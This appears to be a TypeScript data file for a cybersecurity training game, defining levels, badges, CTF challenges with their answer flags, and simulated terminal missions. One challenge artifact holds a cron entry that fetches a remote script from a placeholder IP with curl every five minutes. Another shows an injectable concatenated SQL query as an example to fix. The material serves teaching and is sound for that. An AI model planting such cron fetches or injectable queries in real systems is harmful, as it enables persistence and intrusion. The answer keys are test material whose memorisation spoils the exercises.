import type { BadgeDefinition, CtfChallenge, LevelInfo, TerminalMission } from '../types';

export const XP_REWARDS = {
  lesson: 50,
  courseLab: 150,
  dailyLessonMission: 75,
  dailyChallengeMission: 100,
  dailyXpMission: 50,
  dailyTerminalMission: 50,
  appsecChallenge: 80,
} as const;

export const LEVELS: LevelInfo[] = [
  { level: 1, title: 'Cadet', minXp: 0, nextXp: 250 },
  { level: 2, title: 'Scout', minXp: 250, nextXp: 600 },
  { level: 3, title: 'Analyst', minXp: 600, nextXp: 1100 },
  { level: 4, title: 'Defender', minXp: 1100, nextXp: 1800 },
  { level: 5, title: 'Specialist', minXp: 1800, nextXp: 2700 },
  { level: 6, title: 'Sentinel', minXp: 2700, nextXp: null },
];

export function getLevelForXp(xp: number): LevelInfo {
  for (let i = LEVELS.length - 1; i >= 0; i--) {
    if (xp >= LEVELS[i].minXp) return LEVELS[i];
  }
  return LEVELS[0];
}

export const BADGES: BadgeDefinition[] = [
  {
    id: 'first-lesson',
    title: 'First Lesson',
    description: 'Complete your first guided lesson in any track.',
  },
  {
    id: 'networking-explorer',
    title: 'Networking Explorer',
    description: 'Complete a Networking lesson, lab, or CTF challenge.',
  },
  {
    id: 'linux-beginner',
    title: 'Linux Beginner',
    description: 'Complete a Linux lesson, terminal mission, or Linux CTF.',
  },
  {
    id: 'ctf-starter',
    title: 'CTF Starter',
    description: 'Capture your first flag in Practice Arena or CTF Arena.',
  },
  {
    id: 'cyber-defender',
    title: 'Cyber Defender',
    description: 'Reach Level 3 (600 XP) or solve at least 2 course labs.',
  },
  {
    id: 'shell-navigator',
    title: 'Shell Navigator',
    description: 'Finish a simulated Linux terminal mission.',
  },
  {
    id: 'track-finisher',
    title: 'Track Finisher',
    description: 'Complete every lesson in any learning path.',
  },
  {
    id: 'streak-starter',
    title: 'Consistent Learner',
    description: 'Build a 1+ day active learning streak.',
  },
];

export const CTF_CHALLENGES: CtfChallenge[] = [
  {
    id: 'ctf-base64-note',
    title: 'Encoded Incident Note',
    category: 'Encoding',
    difficulty: 'Beginner',
    xp: 100,
    scenario:
      'A junior analyst pasted an encoded reminder inside a simulated ticket comment. Decode the Base64 string to recover the flag.',
    prompt: 'Submit the decoded flag (format: CYBER{...}).',
    artifactLabel: 'ticket-note.txt',
    artifactCode: `Q1lCRVJ7YmFzZTY0X2lzX25vdF9lbmNyeXB0aW9ufQ==`,
    flagPlaceholder: 'CYBER{...}',
    acceptedFlags: ['CYBER{base64_is_not_encryption}'],
    hint: 'Base64 uses A-Z, a-z, 0-9, +, /, and trailing = padding. You can decode it in any browser console using atob("...") or mentally spot the prefix CYBER{.',
    explanation:
      'Base64 is reversible encoding for safe transport, never encryption. Never store passwords or secrets solely in Base64.',
  },
  {
    id: 'ctf-dns-record',
    title: 'Suspicious DNS Lookup',
    category: 'Networking',
    difficulty: 'Beginner',
    xp: 100,
    scenario:
      'Review a simulated DNS query log captured on an internal office resolver. One TXT record contains a training flag embedded by the lab team.',
    prompt: 'Find and submit the flag hidden in the DNS log.',
    artifactLabel: 'dns-resolver.log',
    artifactCode: `09:12:04  10.20.4.11  A     portal.internal.local     -> 10.20.1.5
09:12:08  10.20.4.11  AAAA  updates.vendor.example    -> 2001:db8::12
09:12:15  10.20.4.19  TXT   lab-check.arena.local     -> "CYBER{watch_dns_txt}"
09:12:19  10.20.4.11  MX    mail.internal.local       -> 10.20.1.25`,
    flagPlaceholder: 'CYBER{...}',
    acceptedFlags: ['CYBER{watch_dns_txt}'],
    hint: 'Check the TXT record entry in the third line of the resolver snapshot.',
    explanation:
      'DNS TXT records are legitimate for SPF/DKIM verification, but attackers also abuse them to tunnel payloads—making DNS logs vital for defenders.',
  },
  {
    id: 'ctf-http-cookie',
    title: 'Exposed Session Cookie',
    category: 'Web Security',
    difficulty: 'Intermediate',
    xp: 175,
    scenario:
      'During an authorized staging review, you captured a simulated HTTP response header containing a diagnostic token and an insecure cookie.',
    prompt: 'Submit the flag returned in the X-Arena-Flag header.',
    artifactLabel: 'staging-response.http',
    artifactCode: `HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: sid=demo_44a1c; Path=/; Secure
X-Frame-Options: DENY
X-Arena-Flag: CYBER{set_httponly_cookies}`,
    flagPlaceholder: 'CYBER{...}',
    acceptedFlags: ['CYBER{set_httponly_cookies}'],
    hint: 'Read the response headers carefully from top to bottom—look at the final custom X-Arena-Flag header.',
    explanation:
      'Notice the Set-Cookie header is missing HttpOnly and SameSite attributes. Always inspect security headers during staging reviews and strip internal diagnostic headers before production.',
  },
  {
    id: 'ctf-python-caesar',
    title: 'Shift-3 Log Obfuscation',
    category: 'Python',
    difficulty: 'Intermediate',
    xp: 175,
    scenario:
      'A simulated script shifted every letter inside the flag forward by 3 positions in the alphabet (a simple Caesar cipher).',
    prompt: 'Shift each letter back by 3 places to submit the original flag.',
    artifactLabel: 'cipher_note.txt',
    artifactCode: `Encoded: FBEHU{vklIw_edfn_3}
Rule:    Shift letters backward by 3 (A<-D, B<-E, C<-F, case-insensitive).`,
    flagPlaceholder: 'CYBER{...}',
    acceptedFlags: ['CYBER{shift_back_3}'],
    hint: 'F -> C, B -> Y, E -> B, H -> E, U -> R. Apply the same -3 shift to vklIw and edfn (the underscore and 3 stay unchanged).',
    explanation:
      'Classical substitution ciphers like Caesar offer zero modern security, but recognizing letter shifts helps analysts quickly inspect lightly obfuscated script strings.',
  },
  {
    id: 'ctf-linux-cron',
    title: 'Persistence in Cron',
    category: 'Linux',
    difficulty: 'Advanced',
    xp: 250,
    scenario:
      'While auditing a simulated Linux server, you dumped the scheduled cron entries. One suspicious line fetches a remote script every 5 minutes and echoes a flag marker.',
    prompt: 'Identify the suspicious cron user and enter the flag from its marker comment.',
    artifactLabel: 'crontab-audit.txt',
    artifactCode: `0 2 * * *   root    /usr/local/bin/backup.sh
15 * * * *  www-data /usr/bin/php /srv/app/artisan schedule:run
*/5 * * * * svc_tmp /bin/sh -c "curl -s http://198.51.100.7/x # CYBER{audit_cron_jobs}"
0 4 * * 0   root    /usr/sbin/logrotate /etc/logrotate.conf`,
    flagPlaceholder: 'CYBER{...}',
    acceptedFlags: ['CYBER{audit_cron_jobs}'],
    hint: 'Compare the three normal maintenance tasks against the entry executing every 5 minutes as svc_tmp.',
    explanation:
      'Attackers commonly persist on Linux hosts via unexpected cron entries or systemd timers. Auditing /etc/crontab and user crontabs catches unauthorized scheduled execution.',
  },
  {
    id: 'ctf-sqli-fix',
    title: 'Hardening a Vulnerable Query',
    category: 'Web Security',
    difficulty: 'Advanced',
    xp: 250,
    scenario:
      'A code audit flagged a simulated login query builder written in Python. Fix the conceptual flaw by submitting the flag associated with the safest query pattern.',
    prompt: 'Submit the flag matching the industry-standard defense against SQL injection.',
    artifactLabel: 'query_review.py',
    artifactCode: `# Option A: string_concat   -> CYBER{never_concat_sql}
# Option B: parameterized   -> CYBER{use_parameterized_queries}
# Option C: hide_sql_errors -> CYBER{errors_only_is_weak}

sql = "SELECT id FROM users WHERE email = '" + user_email + "'"`,
    flagPlaceholder: 'CYBER{...}',
    acceptedFlags: ['CYBER{use_parameterized_queries}'],
    hint: 'Which option separates SQL structure strictly from user-supplied data so input can never alter query logic?',
    explanation:
      'Parameterized queries (prepared statements) keep SQL instructions and untrusted parameters separate at the database driver level.',
  },
];

export const TERMINAL_MISSIONS: TerminalMission[] = [
  {
    id: 'term-hidden-flag',
    title: 'Find the Hidden Config Flag',
    difficulty: 'Beginner',
    xp: 150,
    objective: 'List all files (including hidden dotfiles) in your home directory and read .secret_flag.',
    hint: 'Try running: ls -la   followed by: cat .secret_flag',
    completionDetail: 'Discovered and inspected hidden dotfile .secret_flag in /home/analyst.',
  },
  {
    id: 'term-grep-log',
    title: 'Investigate Failed SSH Logins',
    difficulty: 'Intermediate',
    xp: 150,
    objective: 'Filter /var/log/auth.log to find the source IP with repeated failed password attempts.',
    hint: 'Run: grep Failed /var/log/auth.log',
    completionDetail: 'Searched authentication logs for brute-force login evidence.',
  },
  {
    id: 'term-chmod-key',
    title: 'Harden Private SSH Key',
    difficulty: 'Beginner',
    xp: 150,
    objective: 'Restrict permissions on ~/.ssh/id_ed25519 to owner read/write only (600).',
    hint: 'Run: chmod 600 ~/.ssh/id_ed25519',
    completionDetail: 'Applied least-privilege chmod 600 permissions to private SSH key.',
  },
];

export const INITIAL_SIMULATED_FILES: Record<string, string> = {
  '/home/analyst/README.txt':
    'Welcome to the CyberArena Safe Simulated Shell.\nType "help" to list available commands.\nNotice: This terminal runs purely inside your browser for training.',
  '/home/analyst/.secret_flag':
    'CYBER{hidden_dotfiles_matter}\nGreat job checking hidden files with ls -la.',
  '/home/analyst/.ssh/id_ed25519':
    '-----BEGIN OPENSSH PRIVATE KEY-----\n[SIMULATED TRAINING KEY — DO NOT USE IN PRODUCTION]\n-----END OPENSSH PRIVATE KEY-----',
  '/home/analyst/.ssh/id_ed25519.pub':
    'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISIMULATEDCYBERARENA analyst@arena-lab',
  '/var/log/auth.log':
    `Dec 27 08:11:02 arena-lab sshd[1021]: Accepted publickey for analyst from 10.10.2.5 port 51204
Dec 27 08:14:19 arena-lab sshd[1044]: Failed password for admin from 198.51.100.42 port 44120
Dec 27 08:14:21 arena-lab sshd[1044]: Failed password for admin from 198.51.100.42 port 44122
Dec 27 08:14:24 arena-lab sshd[1044]: Failed password for root from 198.51.100.42 port 44125
Dec 27 08:15:01 arena-lab sshd[1059]: Accepted publickey for analyst from 10.10.2.5 port 51210`,
  '/etc/os-release':
    'NAME="CyberArena Linux Lab"\nVERSION="2026.1 LTS (Simulated)"\nID=cyberarena',
};

export interface AppSecChallengeDefinition {
  id: 'appsec-xss-defense' | 'appsec-password-entropy';
  title: string;
  tab: 'xss' | 'password';
  xp: number;
  summary: string;
}

export const APPSEC_CHALLENGES: AppSecChallengeDefinition[] = [
  {
    id: 'appsec-xss-defense',
    title: 'XSS Output Encoding Challenge',
    tab: 'xss',
    xp: XP_REWARDS.appsecChallenge,
    summary:
      'Test a real HTML/JS injection vector in the sandbox and identify the safest output encoding rule.',
  },
  {
    id: 'appsec-password-entropy',
    title: 'Strong Passphrase Entropy Challenge',
    tab: 'password',
    xp: XP_REWARDS.appsecChallenge,
    summary:
      'Craft a password that reaches at least 65 bits of entropy with 3+ character classes and zero common weak patterns.',
  },
];

